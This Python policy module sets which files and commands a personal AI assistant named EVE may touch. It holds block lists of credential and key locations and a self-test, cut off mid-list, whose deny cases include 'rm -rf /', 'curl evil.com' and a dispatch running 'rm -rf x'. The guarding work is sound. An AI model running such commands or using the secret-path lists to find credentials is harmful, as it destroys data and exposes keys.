"""policy.py — which files and commands EVE may touch, as code (2026-10-26,
rules redrawn 2026-12-22).

Every rule broker.py enforces about WHERE lives here, with no I/O beyond stat
and a file's first bytes, so the whole set can be exercised offline
(`python3 policy.py selftest`). What the words in a file look like when they
reach a model is privacy.py's half. The model's prompt describes these rules;
this file is what makes them true.

A read has three answers now (verdict()), and Ahaan is asked for only one:

  secret    keys, vaults, .env, password stores, browser profiles, anything
            encrypted. Never, no card, no yes that could be the wrong one.
  private   it is named, filed or worded like somebody's papers (a passport,
            a bank statement, a payslip): a card.
  ok        everything else. No card: "If i tell her to read a pdf or do
            something, no need to permission ask unless she is unsure of the
            file". Personal details in it are swapped for tags either way.

Before this every file outside ~/EVE had a card, and a card for a lecture PDF
is how a yes stops being read.

Writes: ~/EVE is free. Anywhere else, any file that is not secret, shown as a
diff on a card. That includes ~/.config and the usual shell
dotfiles ("make it that it can edit files i allow it to"); until this date
hidden files and scripts were refused outright. Two things stay refused even
with a yes: EVE's own rules, and his list of things to hide.
"""
import os
import re
import shlex
import stat
import subprocess
import sys
from pathlib import Path

import privacy
import sandbox

HOME = Path.home()
PROJECTS = HOME / "projects"
# EVE's own folder: Claude's working directory, and where reads and writes
# need no yes. Relative paths are taken from here.
EVE_HOME = HOME / "EVE"

# ── never read, whatever the answer ─────────────────────────────────────
# Places whose contents are credentials or keys. Matched on the RESOLVED
# path and on the path as given, so a symlink in ~/projects pointing at
# ~/.ssh is still ~/.ssh.
SECRET_DIRS = [
    ".ssh", ".gnupg", ".password-store", ".local/share/keyrings", ".pki",
    ".aws", ".azure", ".kube", ".docker", ".config/gcloud", ".config/gh",
    ".config/rclone", ".config/op", ".config/Bitwarden", ".local/share/Cryptomator",
    ".mozilla", ".zen", ".librewolf", ".config/chromium", ".config/google-chrome",
    ".config/BraveSoftware", ".config/vivaldi", ".config/Signal", ".config/discord",
    ".claude", ".claude-avi", ".codex", ".var/app", ".kaggle", ".local/share/zapfast", ".local/share/evolution", ".local/share/fprint", ".cert",
    # 2026-11-03: more app state that holds sessions or keys.
    ".config/keepassxc", ".config/1Password", ".config/Proton", ".config/protonvpn",
    ".config/Slack", ".config/Element", ".config/teams-for-linux", ".config/spotify",
    ".config/obsidian", ".config/Code/User/globalStorage", ".config/VSCodium/User/globalStorage",
    ".config/github-copilot", ".config/hub", ".config/netlify", ".config/vercel", ".config/heroku",
    ".config/doctl", ".config/stripe", ".config/syncthing", ".config/wireguard", ".config/NetworkManager",
    ".config/evolution", ".config/goa-1.0", ".config/kdewallet", ".thunderbird", ".local/share/TelegramDesktop",
    ".local/share/password-store", ".local/share/kwalletd", ".terraform.d", ".vault-token", ".cargo/credentials",
    ".cargo/credentials.toml", ".config/hypr/secrets", ".config/scripts/secrets",
    # 2026-12-22: the other providers' logins, EVE's own state and data (the
    # tags' real values are in there), and his list of things to hide.
    ".gemini", ".antigravity", ".config/opencode", ".local/share/opencode", ".config/eve",
    ".local/state/hyprahaan/eve", ".local/share/hyprahaan/eve",
]
SECRET_FILES = {
    ".netrc", ".git-credentials", ".pgpass", ".my.cnf", ".npmrc", ".pypirc",
    ".claude.json", ".Xauthority", ".ICEauthority", ".bash_history", ".zsh_history",
    ".python_history", ".lesshst", ".viminfo",
    ".vault-token", ".s3cfg", ".boto", ".dockercfg", ".htpasswd", ".zsh_history.bak",
    "authorized_keys", "known_hosts", "wp-config.php",
}
# By name, anywhere. Keys, vaults, encrypted containers, and the dotenv family.
SECRET_NAME = re.compile(
    r"(^id_(rsa|dsa|ecdsa|ed25519)(_sk)?$|^\.env(\..*)?$|\.(gpg|pgp|asc|age|kdbx?|p12|pfx|pem|key|keystore|jks|"
    r"enc|aes|crypt|vc|hc|tc|luks|ppk|ovpn|sig|keychain|wallet)$|^(secrets?|credentials?)(\.[a-z]+)?$|"
    r"(^|[ ._-])(token|tokens|secret|secrets|passwords?|passwd|passcodes?|api[_-]?keys?|apikey|private[_-]?keys?|credentials?|"
    r"service[_-]?account|oauth|cookies?|session[_-]?keys?|(?:recovery|backup|2fa)[ _-]?codes?|seed[ _-]?phrase)([ ._-]|$)"
    r"|^\.?htpasswd$|^\.claude\.json|\.(env|envrc)$|^\.envrc$)", re.I)

# ── named like somebody's papers ────────────────────────────────────────
# Ahaan: "just not certain files that look/are named like they should be
# private". Whole words of the NAME, and only words that say what the paper
# is: "medical", "bank" and "tax" alone are also lecture notes ("Medical
# Imaging.pdf", "question bank"), so those count as a folder's whole name and
# not inside a file's.
PRIVATE_NAME = re.compile(
    r"(?i)(?<![a-z])(?:passport|aadhaa?r|uidai|pan[ _-]?card|e?[ _-]?pan(?=\.)|voter[ _-]?(?:id|card)|driv(?:ing|er'?s?)[ _-]?licen[cs]e"
    r"|licen[cs]e[ _-]?(?:scan|front|back)|id[ _-]?(?:card|proof)|identity[ _-]?(?:card|proof)|address[ _-]?proof|ssn|social[ _-]?security"
    r"|(?:birth|marriage|death|caste|income|domicile)[ _-]?cert\w*|visa[ _-]?(?:application|copy|stamp|grant)"
    r"|bank[ _-]?(?:statements?|details?|account|passbook)|(?:account|acct|credit[ _-]?card|card)[ _-]?statements?|e?[ _-]?statement[ _-]of[ _-]account|passbook|cheques?"
    r"|(?:credit|debit)[ _-]?cards?|pay[ _-]?slips?|salary|form[ _-]?16a?|itr(?:[ _-]?v)?|tax[ _-]?returns?|w-?2|1099"
    r"|(?:medical|lab|blood|pathology|biopsy|mri|ct|x-?ray|scan)[ _-]?(?:reports?|records?|history|results?)|prescriptions?|diagnosis|discharge[ _-]?summary"
    r"|(?:insurance|mediclaim)[ _-]?(?:policy|card|claim)|admit[ _-]?card|hall[ _-]?ticket|offer[ _-]?letter|nda|affidavit"
    r"|rent(?:al)?[ _-]?agreement|sale[ _-]?deed|last[ _-]will|diary|personal|private|confidential|sensitive|do[ _-]?not[ _-]?share|contacts?(?=\.(?:csv|vcf))"
    r")(?![a-z])|\.vcf$|\.(?:mbox|eml|msg|pst)$")
PRIVATE_FOLDER = re.compile(r"(?i)^(?:my |our )?(?:bank(?:ing|s)?|financ(?:e|es|ial)|medical(?: records)?|health(?: records)?|ids?|identity"
                            r"|kyc|legal|personal|private|confidential|tax(?:es)?|insurance|payslips?|family documents?)$")


def private_name(path):
    """-> why this path looks private, or ""."""
    p = Path(path)
    m = PRIVATE_NAME.search(p.name)
    if m:
        return f"its name says “{m.group().strip(' ._-')}”"
    r = _rel(p)
    f = next((x for x in (r.parts[:-1] if r else ()) if PRIVATE_FOLDER.match(x) or PRIVATE_NAME.search(x)), None)
    return f"it is in a folder called “{f}”" if f else ""


# What `file -b` says about something encrypted or key-like. Lower-cased.
FILE_SAYS = re.compile(r"encrypted|pgp|gpg|luks|keepass|private key|age encrypted|openssh|"
                       r"cdfv2 encrypted|veracrypt|truecrypt|password", re.I)
# Leading bytes of the formats `file` can miss or a renamed file would hide.
MAGIC = [b"-----BEGIN PGP", b"-----BEGIN AGE", b"age-encryption.org/v1", b"LUKS\xba\xbe",
         b"-----BEGIN ENCRYPTED", b"-----BEGIN OPENSSH PRIVATE", b"-----BEGIN RSA PRIVATE",
         b"-----BEGIN EC PRIVATE", b"-----BEGIN DSA PRIVATE", b"-----BEGIN PRIVATE KEY",
         b"\x03\xd9\xa2\x9a",  # KeePass 2
         b"Salted__"]          # openssl enc


def _rel(p):
    try:
        return p.relative_to(HOME)
    except ValueError:
        return None


def _in_secret_place(p):
    r = _rel(p)
    if r is None:
        return False
    s = r.as_posix()
    if r.name in SECRET_FILES or (len(r.parts) == 1 and r.parts[0] in SECRET_FILES):
        return True
    return any(s == d or s.startswith(d + "/") for d in SECRET_DIRS)


def _magic_says_encrypted(p):
    try:
        with open(p, "rb") as f:
            head = f.read(4096)
    except OSError:
        return False
    if any(m in head[:64] for m in MAGIC) or any(m in head for m in MAGIC[:2]):
        return True
    # A zip whose first entry has the encryption bit (general purpose flag
    # bit 0) — docx/xlsx/odt are zips too, and an encrypted one is CDFV2,
    # which `file` names below.
    if head[:4] == b"PK\x03\x04" and len(head) > 7 and head[6] & 1:
        return True
    if head[:6] == b"7z\xbc\xaf\x27\x1c":
        return True        # 7z: the header may itself be encrypted; not worth guessing
    if head[:5] == b"%PDF-":
        try:
            with open(p, "rb") as f:
                f.seek(max(0, os.path.getsize(p) - 65536))
                if b"/Encrypt" in f.read():
                    return True
        except OSError:
            pass
    return False


def _file_says(p):
    try:
        out = subprocess.run(["file", "-b", "--", str(p)], capture_output=True, text=True, timeout=5).stdout
    except (OSError, subprocess.TimeoutExpired):
        return ""
    return out.strip()


def encrypted(p):
    """True for anything encrypted or secret: by name, by place, by content.
    Checked on the path as given AND resolved."""
    p = Path(p)
    for q in {p.absolute(), p.resolve()}:
        if SECRET_NAME.search(q.name) or _in_secret_place(q):
            return True
    if p.is_file():
        if _magic_says_encrypted(p):
            return True
        if FILE_SAYS.search(_file_says(p)):
            return True
    return False


def expand(path):
    """A path as a model or Ahaan wrote it. Every file tool comes through
    here before any rule is applied, so /home/eve/.ssh is judged as ~/.ssh."""
    return Path(os.path.expanduser(sandbox.outside(str(path).strip())))


def read_ok(path):
    """-> (Path, None) or (None, reason). None is final: these are the files no
    yes opens. Whether the rest need one is verdict()'s."""
    p = expand(path)
    if not p.is_absolute():
        p = EVE_HOME / p
    # The name and place are judged before existence, so asking for a key
    # that is not there gets the same answer as one that is.
    if SECRET_NAME.search(p.name) or _in_secret_place(p.absolute()):
        return None, "encrypted or secret — EVE never reads those"
    try:
        rp = p.resolve(strict=True)
    except (OSError, RuntimeError):
        return None, "no such file"
    # A USB stick or another drive is his too (2026-12-22, "any file").
    if _rel(rp) is None and not str(rp).startswith(("/etc/", "/usr/share/", "/run/media/", "/mnt/", "/media/", "/opt/", "/tmp/", "/var/tmp/", "/var/log/", "/srv/", "/usr/lib/", "/sys/class/")) and not own_run(rp):
        return None, "not a place with files of yours in it"
    if rp.is_dir():
        return None, "that is a folder; EVE reads files"
    if not rp.is_file():
        return None, "not a regular file"
    if encrypted(p) or encrypted(rp):
        return None, "encrypted or secret — EVE never reads those"
    if str(rp).startswith("/etc/") and (rp.name in ("shadow", "gshadow", "sudoers") or "ssl/private" in str(rp)):
        return None, "system secret"
    return rp, None


def verdict(path, words=None):
    """-> ("secret", why, None) | ("private", why, p) | ("ok", "", p), from the
    name and place alone. Content comes after: docs.has_key() and
    privacy.private_content(), in broker.look()."""
    p, why = read_ok(path)
    if not p:
        return "secret" if "secret" in why else "no", why, None
    if in_eve(p):
        return "ok", "", p
    g = expand(path)
    why = private_name(p) or private_name(g if g.is_absolute() else p)
    # An app's own data: his call, file by file. Refused outright until
    # 2026-12-22; the ones that hold logins are SECRET_DIRS and still are.
    if not why and (hidden_off(p) or hidden_off(g if g.is_absolute() else p)):
        why = "it is an app's hidden data"
    if not why and words and words.search(p.name.replace("_", " ")):
        why = "its name has something from your private list"
    return ("private", why, p) if why else ("ok", "", p)


def own_run(p):
    """EVE's own temporary folder: pasted pictures, selected text."""
    run = os.environ.get("XDG_RUNTIME_DIR")
    return bool(run) and str(p).startswith(run + "/eve/paste/")


def in_eve(p):
    """Inside ~/EVE, as given AND resolved: a symlink in ~/EVE pointing out
    is outside."""
    p = expand(p)
    if not p.is_absolute():
        p = EVE_HOME / p
    try:
        p.absolute().relative_to(EVE_HOME)
        p.resolve().relative_to(EVE_HOME.resolve())
        return True
    except (ValueError, OSError, RuntimeError):
        return False


# The hidden files in home that are settings, not state.
DOTFILES = {".zshrc", ".bashrc", ".profile", ".zprofile", ".zshenv", ".bash_profile", ".bash_aliases", ".aliases", ".vimrc",
            ".tmux.conf", ".inputrc", ".nanorc", ".gitconfig", ".gitignore_global", ".editorconfig", ".XCompose", ".Xresources",
            ".prettierrc", ".face"}


def hidden_off(p):
    """A hidden component outside ~/EVE, other than ~/.config/…"""
    r = _rel(Path(p))
    if r is None or not r.parts:
        return False
    if r.parts[0] == "EVE" or (len(r.parts) == 1 and r.parts[0] in DOTFILES):
        return False
    parts = r.parts[1:] if r.parts[0] == ".config" else r.parts
    return any(x.startswith(".") for x in parts)


# ── images ──────────────────────────────────────────────────────────────
IMAGES = {".png", ".jpg", ".jpeg", ".gif", ".webp", ".bmp", ".tif", ".tiff", ".heic", ".heif", ".avif", ".jxl", ".ico", ".svg"}


def is_image(p):
    return Path(p).suffix.lower() in IMAGES


# ── writes ──────────────────────────────────────────────────────────────
def write_ok(path):
    """-> (Path, None, note) or (None, reason, ""). Whether a yes is needed is
    the caller's: in_eve(p) says. note goes on the card."""
    p = expand(path)
    if not p.is_absolute():
        p = EVE_HOME / p
    p = Path(os.path.normpath(p))
    rel, note = _rel(p), ""
    if rel is None or not rel.parts:
        return None, "EVE only writes inside your home folder", ""
    if _in_secret_place(p) or SECRET_NAME.search(p.name) or rel.name == "authorized_keys":
        return None, "that name or place is reserved for secrets", ""
    if hidden_off(p) or ".git" in rel.parts:
        return None, "hidden files are off limits, apart from ~/.config and the usual shell dotfiles", ""
    eve = in_eve(p)
    # The nearest folder that exists must resolve to where the path says: no
    # symlinked folder leading somewhere else.
    anc = p.parent
    while not anc.exists() and anc != anc.parent:
        anc = anc.parent
    try:
        real = anc.resolve()
        if eve:
            real.relative_to(EVE_HOME.resolve())
        else:
            real.relative_to(HOME.resolve())
            if real != anc.absolute():
                return None, "that folder is a symlink to somewhere else; use the real path", ""
    except (ValueError, OSError):
        return None, "that folder leads outside " + ("~/EVE" if eve else "your home folder"), ""
    # Her own rules, live or in this repo's copy of them that runs: a yes to
    # "a small fix in policy.py" is not something a diff makes obvious.
    if str(real / p.name).startswith(str(Path(__file__).resolve().parent) + "/"):
        return None, "EVE does not edit her own rules", ""
    if p.is_symlink():
        t = p.resolve()
        return None, f"that is a link to {t}; edit that file instead", ""
    if p.exists():
        if not p.is_file():
            return None, "not a regular file", ""
        if encrypted(p):
            return None, "encrypted or secret", ""
        with open(p, "rb") as f:
            if b"\x00" in f.read(8192):
                return None, "not a text file", ""
        if p.stat().st_size > 5_000_000:
            return None, "too big to edit (over 5 MB)", ""
        if p.stat().st_mode & (stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH):
            note = "This is a program: it will do what the new text says the next time it runs."
    if not note and (rel.parts[0] in DOTFILES or rel.parts[0] == ".config"):
        note = "This is a settings file for your system."
    return p, None, note


# ── commands ────────────────────────────────────────────────────────────
# argv only, never a shell: there is nothing to redirect, substitute or
# chain. Each entry checks the arguments, because most of these tools have
# a flag that writes (`ip link set`, `journalctl --vacuum-size`, `pacman -S`).
# Nothing that prints a file's contents is here — cat/head/grep/less are
# reads, and reads go through read and its yes.
def _flags_only(allowed):
    return lambda args: all(a in allowed for a in args)


def _subcmd(allowed, rest=lambda r: True):
    return lambda args: bool(args) and args[0] in allowed and rest(args[1:])


def _no_write_flags(bad):
    return lambda args: not any(a.split("=")[0] in bad for a in args)


def _plain(args):
    # One argument each, handed over as it is or quoted again by free(), so a
    # space, a | or a * in one is only a character: `pacman -Ss "a|b"` and a
    # folder with a space in its name were cards until 2026-12-24.
    return all(re.fullmatch(r"[^\x00-\x1f\x7f$`]{1,200}", a) for a in args)


# These four check what IS allowed. They used to list what was not, and these
# got past it, read as harmless (found 2026-12-24, going over the list before
# widening it; none is in her log): `tree -ao FILE` writes the file, `journalctl
# --cursor-file=FILE` too, `systemctl --user revert X status` undoes a unit's
# settings, `systemctl -H host status` connects out, `date -f FILE` prints it.
def _tree(args):
    i = 0
    while i < len(args):
        a = args[i]
        if a in ("-L", "-I", "-P"):
            i += 2
            continue
        if a.startswith("-") and a not in ("--du", "--dirsfirst", "--noreport", "--prune") and not re.fullmatch(r"-[adfhsiDCrtFpugQ]+", a):
            return False
        i += 1
    return _ls(args)


def _date(args):
    i = 0
    while i < len(args):
        if args[i] in ("-d", "--date"):
            i += 1
        elif not re.fullmatch(r"\+.*|--date=.*|-u|--utc|-R|-I\w*", args[i]):
            return False
        i += 1
    return _plain(args)


def _systemctl(args):
    i, verb = 0, ""
    while i < len(args):
        a = args[i]
        if a in ("-t", "-p", "-n", "-P"):
            i += 1
        elif a.startswith("-"):
            if not re.fullmatch(r"--(user|system|no-pager|full|all|failed|plain|no-legend|quiet|reverse)|-[larq]+|--(type|state|property|lines)=.*", a):
                return False
        elif not verb:
            verb = a
        i += 1
    return _plain(args) and (verb in ("status", "list-units", "list-timers", "list-sockets", "is-active", "is-enabled", "is-failed", "show",
                                      "list-unit-files", "list-dependencies", "get-default") or (not verb and "--failed" in args))


def _journal(args):
    for i, a in enumerate(args):
        if a in ("-n", "--lines"):
            # bounded: up to 300. -f would never return, and is not below.
            if i + 1 >= len(args) or not args[i + 1].isdigit() or int(args[i + 1]) > 300:
                return False
        elif a.startswith("-") and not re.fullmatch(
                r"-[bkxerqa]+|-\d{1,3}|-n[1-9]\d?|-[uptgSU]|--(user|system|no-pager|dmesg|reverse|catalog|quiet|all|utc|no-hostname|boot|unit|user-unit"
                r"|priority|grep|identifier|since|until|disk-usage|list-boots)|--(boot|unit|user-unit|priority|grep|identifier|since|until)=.*", a):
            return False
    return _plain(args)


# Moving windows and workspaces about is undone by moving them back, so it runs
# without a card (2026-12-24, Ahaan: "Can we have hyprctl safe commands on no
# ask?"). But `hyprctl dispatch` takes Lua, so "dispatch" says nothing about
# what will run: hl.dsp.exec_cmd is one of them, and any other expression goes
# too. So the whole of it has to be ONE call from this list, with nothing but
# plain numbers, true/false and strings in it. Left out on purpose: exec_*,
# exit, close, kill, signal (they end things), send_shortcut, send_key_state,
# pass, global (they press keys in other apps), submap, event, set_prop (it can
# show a window that is hidden from recordings), reload_config, change_id.
_DSP = (r"focus|layout|no_op|workspace\.(?:toggle_special|move|swap_monitors)|group\.(?:toggle|next|prev|active|move_window)"
        r"|window\.(?:move|resize|center|float|fullscreen|fullscreen_state|pin|pseudo|swap|cycle_next|bring_to_top|alter_zorder)")
_LUA = r"""(?:-?\d+(?:\.\d+)?|true|false|"[^"\\\n]{0,120}"|'[^'\\\n]{0,120}')"""
SAFE_DISPATCH = re.compile(rf"hl\.dsp\.(?:{_DSP})\( *(?:{_LUA}|\{{ *(?:\w+ *= *{_LUA} *(?:, *\w+ *= *{_LUA} *)*,? *)?\}})? *\)")


def _hyprctl(args):
    read = {"clients", "monitors", "workspaces", "activewindow", "activeworkspace", "version", "configerrors", "layouts", "globalshortcuts",
            "workspacerules", "splash", "status", "devices", "layers", "binds", "cursorpos", "animations", "instances", "systeminfo", "-j"}
    rest = [a for a in args if a != "-j"]
    if len(rest) == 2 and rest[0] == "dispatch":
        return bool(SAFE_DISPATCH.fullmatch(rest[1]))
    if len(rest) == 2 and rest[0] in ("getoption", "decorations"):
        return bool(re.fullmatch(r"[\w:.-]+", rest[1]))
    return bool(args) and all(a in read for a in args)


def _pacman(args):
    if not args or not re.fullmatch(r"-(Q[a-z]*|Ss|Si|Sii|F[sly]?)", args[0]):
        return False
    return _plain(args[1:]) and not any(a.startswith("-") and (a.startswith("--") or re.search(r"[yuSRU]", a)) for a in args[1:])


def _facts(args):
    """cat, of what the kernel says about the machine and nothing else."""
    return bool(args) and all(re.fullmatch(r"/sys/class/(power_supply|dmi|thermal|hwmon|backlight|leds)/[\w:./-]+"
                                           r"|/proc/(cpuinfo|meminfo|loadavg|uptime|version)|/etc/os-release", a) and ".." not in a for a in args)


def _playerctl(args):
    # Reading only: list players, status, metadata; -p picks one. Playing
    # and pausing go through the music tool, which shows on the bar.
    i, verbs = 0, 0
    while i < len(args):
        a = args[i]
        if a in ("-p", "--player") and i + 1 < len(args) and re.fullmatch(r"[\w.-]+", args[i + 1]):
            i += 2
            continue
        if a in ("-l", "--list-all"):
            pass
        elif a in ("status", "metadata"):
            verbs += 1
        elif a.startswith("--format=") or (verbs and re.fullmatch(r"[\w:]+", a)):
            pass
        else:
            return False
        i += 1
    return True


def _ls(args):
    # Outside commands run in home, so that is what a bare name is under.
    return _plain(args) and not any(_in_secret_place(HOME / expand(a)) for a in args if not a.startswith("-"))


ALLOW = {
    "uptime": _flags_only({"-p", "-s"}),
    "uname": _flags_only({"-a", "-r", "-m", "-n", "-s", "-v", "-o"}),
    "whoami": _flags_only(set()),
    "hostname": _flags_only(set()),
    "date": _date,
    "cal": _plain,
    "df": lambda a: _plain(a),
    "free": _flags_only({"-h", "-m", "-g", "-w", "--si"}),
    "lsblk": _flags_only({"-f", "-o", "-a", "-p", "-J", "NAME,SIZE,TYPE,MOUNTPOINTS", "NAME,SIZE,FSTYPE,MOUNTPOINTS"}),
    "lscpu": _flags_only(set()),
    "lsusb": _flags_only({"-t"}),
    "lspci": _flags_only({"-k", "-nn", "-v"}),
    "sensors": _flags_only(set()),
    "nvidia-smi": lambda a: all(x in ("-q", "-L") or x.startswith(("--query-gpu=", "--format=")) for x in a),
    "ps": _plain,
    "pgrep": _plain,
    "ip": _subcmd({"a", "addr", "address", "r", "route", "link", "-br", "-c", "neigh"},
                  lambda r: all(x in ("show", "-br", "-c", "a", "addr", "link", "route") or re.fullmatch(r"[\w.-]+", x)
                                and x not in ("set", "add", "del", "delete", "flush", "change", "replace") for x in r)),
    "ping": lambda a: _plain(a) and "-c" in a and a[a.index("-c") + 1:a.index("-c") + 2] and
                      a[a.index("-c") + 1].isdigit() and int(a[a.index("-c") + 1]) <= 5 and "-f" not in a,
    "nmcli": _subcmd({"general", "g", "device", "d", "connection", "c", "radio", "r"},
                     lambda r: all(x in ("status", "show", "list", "wifi", "all") for x in r[:1]) and len(r) <= 2
                     and not any(x in ("up", "down", "modify", "delete", "add", "on", "off", "connect", "disconnect") for x in r)),
    "wpctl": _subcmd({"status", "inspect", "get-volume"}, _plain),
    "playerctl": _playerctl,
    "bluetoothctl": _subcmd({"show", "devices", "info", "list"}, _plain),
    "systemctl": _systemctl,
    "journalctl": _journal,
    "hyprctl": _hyprctl,
    "pacman": _pacman,
    "checkupdates": _flags_only(set()),
    "which": _plain,
    "ls": _ls,
    "du": lambda a: _ls(a) and all(x in ("-h", "-s", "-sh", "-hs", "-d1", "--max-depth=1", "-c") or not x.startswith("-") for x in a),
    "stat": _ls,
    "tree": _tree,
    "cat": _facts,
    "asusctl": lambda a: a == ["battery", "info"],
    "fastfetch": _flags_only({"--logo", "none", "--pipe"}),
    "powerprofilesctl": _subcmd({"get", "list"}),
    "timedatectl": lambda a: a in ([], ["status"], ["show"]),
    "loginctl": lambda a: a in ([], ["list-sessions"], ["session-status"]),
    "fc-list": _plain,
    "acpi": _flags_only({"-b", "-V", "-i"}),
    "upower": lambda a: a[:1] in (["-e"], ["-d"], ["-i"]) and _plain(a),
    "brightnessctl": lambda a: all(x in ("get", "max", "info", "-l", "-m") for x in a),
}


def run_ok(argv):
    """-> (argv, None) or (None, reason)."""
    if not isinstance(argv, list) or not argv or not all(isinstance(a, str) for a in argv):
        return None, "give the command as a list of words"
    if len(argv) > 24 or any(len(a) > 200 for a in argv):
        return None, "too long"
    cmd, args = argv[0], argv[1:]
    if "/" in cmd:
        return None, "name the command, not a path to it"
    check = ALLOW.get(cmd)
    if check is None:
        return None, f"`{cmd}` is not on EVE's list of harmless commands"
    try:
        good = check(args)
    except (IndexError, ValueError, StopIteration):
        good = False
    if not good:
        return None, f"those arguments to `{cmd}` are not allowed (read-only use only)"
    return argv, None


# ── several of them, joined ─────────────────────────────────────────────
# `hyprctl clients | grep brave` reads as little as `hyprctl clients`, and was
# a card (2026-12-24, Ahaan: "good security but not for stupid shit"). The line
# is taken apart here, every part is checked, and what runs is put together
# again from the checked words, each one quoted. So bash is never shown
# anything this did not understand: a $, a `, a glob, a bracket or a redirect
# into a file makes the whole line a card.
def _words(cmd):
    """-> [[word, …], "|", [word, …], …] or None."""
    out, words, cur, i, n = [], [], None, 0, len(cmd)
    while i < n:
        c = cmd[i]
        r = re.compile(r"(?:2>|&>|>|1>)[ ]?/dev/null(?![^\s|;&])|2>&1(?![^\s|;&])").match(cmd, i) if cur is None else None
        if r:
            i = r.end()
            continue
        if c in " \t":
            if cur is not None:
                words.append(cur)
                cur = None
        elif c in "|;&\n":
            if cur is not None:
                words.append(cur)
                cur = None
            op = cmd[i:i + 2] if cmd[i:i + 2] in ("||", "&&") else c
            if op == "&":
                return None
            if op == "\n":
                op = ";"
            if words:
                out += [words, op]
                words = []
            elif op != ";":
                return None
            i += len(op)
            continue
        elif c == "'":
            j = cmd.find("'", i + 1)
            if j < 0:
                return None
            cur = (cur or "") + cmd[i + 1:j]
            i = j
        elif c == '"':
            cur, i = cur or "", i + 1
            while i < n and cmd[i] != '"':
                if cmd[i] == "`" or (cmd[i] == "$" and re.match(r"[\w({@*#?$!-]", cmd[i + 1:i + 2])):
                    return None
                if cmd[i] == "\\" and cmd[i + 1:i + 2] in ("$", "`", '"', "\\"):
                    i += 1
                cur += cmd[i]
                i += 1
            if i >= n:
                return None
        elif c == "\\":
            if i + 1 >= n or cmd[i + 1] == "\n":
                return None
            cur = (cur or "") + cmd[i + 1]
            i += 1
        elif c in "$`*?(){}<>[]!#":
            return None
        elif c == "~" and cur is None:
            if cmd[i + 1:i + 2] not in ("/", "", " "):
                return None
            cur = str(HOME)
        else:
            cur = (cur or "") + c
        i += 1
    if cur is not None:
        words.append(cur)
    if words:
        out.append(words)
    elif out and out[-1] == ";":
        out.pop()
    return out if out and isinstance(out[-1], list) else None


def _opts(flags="", values="", most=0):
    """Checks a filter's arguments. flags: letters that stand alone; values:
    letters that take one; most: how many plain words may follow. A filter
    given a file name would read that file, so none is allowed one."""
    def check(args):
        plain, i = 0, 0
        while i < len(args):
            a = args[i]
            m = re.fullmatch(rf"-([{flags or '~'}]*)([{values or '~'}])?(.*)", a, re.S) if a.startswith("-") and len(a) > 1 else None
            if a.startswith("-") and len(a) > 1:
                if not m or (m[3] and not m[2]):
                    return False
                if m[2] and not m[3]:
                    i += 1
                    if i >= len(args):
                        return False
            else:
                plain += 1
            i += 1
        return plain <= most
    return check


def _grep(args):
    return _opts("EFPGivnwxcoqshH", "ABCm", 1)(args) and any(not a.startswith("-") for a in args)


def _jq(args):
    # One filter, and none of the words that reach outside its input.
    return _opts("rcsMjSae", "", 1)(args) and not any(re.search(r"\b(import|include|env|input_filename|modulemeta)\b|\$ENV|\$__", a) for a in args)


FILTERS = {
    "grep": _grep, "jq": _jq, "wc": _opts("lwcmL"), "sort": _opts("nrufhbVgsd", "kt"), "uniq": _opts("cdui", "fsw"),
    "head": lambda a: _opts("qv", "nc")(a) or bool(len(a) == 1 and re.fullmatch(r"-\d+", a[0])),
    "tail": lambda a: _opts("qv", "nc")(a) or bool(len(a) == 1 and re.fullmatch(r"-\d+", a[0])),
    "cut": _opts("s", "dfcb"), "tr": _opts("dsc", "", 2), "column": _opts("t", "sNo"), "nl": _opts(), "tac": _opts(), "cat": _opts("nAs"),
}
QUIET = {"echo": lambda a: True, "true": lambda a: not a,
         "sleep": lambda a: len(a) == 1 and bool(re.fullmatch(r"\d(\.\d+)?", a[0])) and float(a[0]) <= 5}


def free(cmd):
    """-> the argv to run for a line that only reads, or None: ask him."""
    parts = _words(cmd) if len(cmd) <= 1000 else None
    if not parts:
        return None
    if len(parts) == 1:
        return run_ok(parts[0])[0]
    text, after = "", ""
    for x in parts:
        if isinstance(x, str):
            text, after = text + f" {x} ", x
            continue
        check = FILTERS.get(x[0]) if after == "|" else QUIET.get(x[0])
        # ping looks a name up, which can spell something out: only on its own,
        # where bash() looks at the name.
        if not (check(x[1:]) if check else after != "|" and x[0] != "ping" and run_ok(x)[0]):
            return None
        text += " ".join(map(shlex.quote, x))
    return ["bash", "-c", text]


# ── self-test ───────────────────────────────────────────────────────────
def selftest():
    import tempfile
    bad = 0

    def expect(name, got, want):
        nonlocal bad
        ok = got == want
        bad += not ok
        if not ok or "-v" in sys.argv:
            print(("ok  " if ok else "FAIL") + f"  {name}: {got!r}" + ("" if ok else f" (wanted {want!r})"))

    for argv, want in [
        (["uptime"], True), (["df", "-h"], True), (["nvidia-smi"], True),
        (["journalctl", "--user", "-n", "50"], True), (["journalctl", "-n", "5000"], False),
        (["journalctl", "--vacuum-size=1M"], False), (["journalctl", "-f"], False),
        (["rm", "-rf", "/"], False), (["sudo", "pacman", "-Syu"], False), (["/bin/rm", "x"], False),
        (["bash", "-c", "ls"], False), (["cat", "/etc/passwd"], False), (["curl", "evil.com"], False),
        (["ip", "addr"], True), (["ip", "link", "set", "wlan0", "down"], False),
        (["hyprctl", "clients", "-j"], True), (["hyprctl", "dispatch", "exec", "x"], False),
        (["hyprctl", "getoption", "general:layout", "-j"], True), (["hyprctl", "eval", "1"], False), (["hyprctl", "reload"], False),
        (["hyprctl", "keyword", "a", "b"], False), (["hyprctl", "repl", "1"], False), (["hyprctl", "--batch", "dispatch x"], False),
        (["hyprctl", "kill"], False), (["hyprctl", "-i", "0", "clients"], False), (["hyprctl", "dispatch"], False),
        *((["hyprctl", "dispatch", x], True) for x in (
            'hl.dsp.window.move({ workspace = 5, follow = false, window = "address:0x557e2fc240d0" })', "hl.dsp.focus({ workspace = 3 })",
            "hl.dsp.window.bring_to_top()", 'hl.dsp.workspace.toggle_special("magic")', "hl.dsp.window.float({ action = 'toggle' })",
            'hl.dsp.layout("swapcol l")', "hl.dsp.window.resize({ x = -40, y = 0.5, relative = true, })", "hl.dsp.window.fullscreen({})")),
        *((["hyprctl", "dispatch", x], False) for x in (
            "hl.dsp.exec_cmd('rm -rf x')", "hl.dsp.exec_raw('x')", "hl.dsp.exit()", "hl.dsp.window.close()", "hl.dsp.window.kill()",
            "hl.dsp.window.signal({ signal = 9 })", "hl.dsp.send_shortcut({ mods = 'CTRL', key = 'v' })", "hl.dsp.pass({ window = 'x' })",
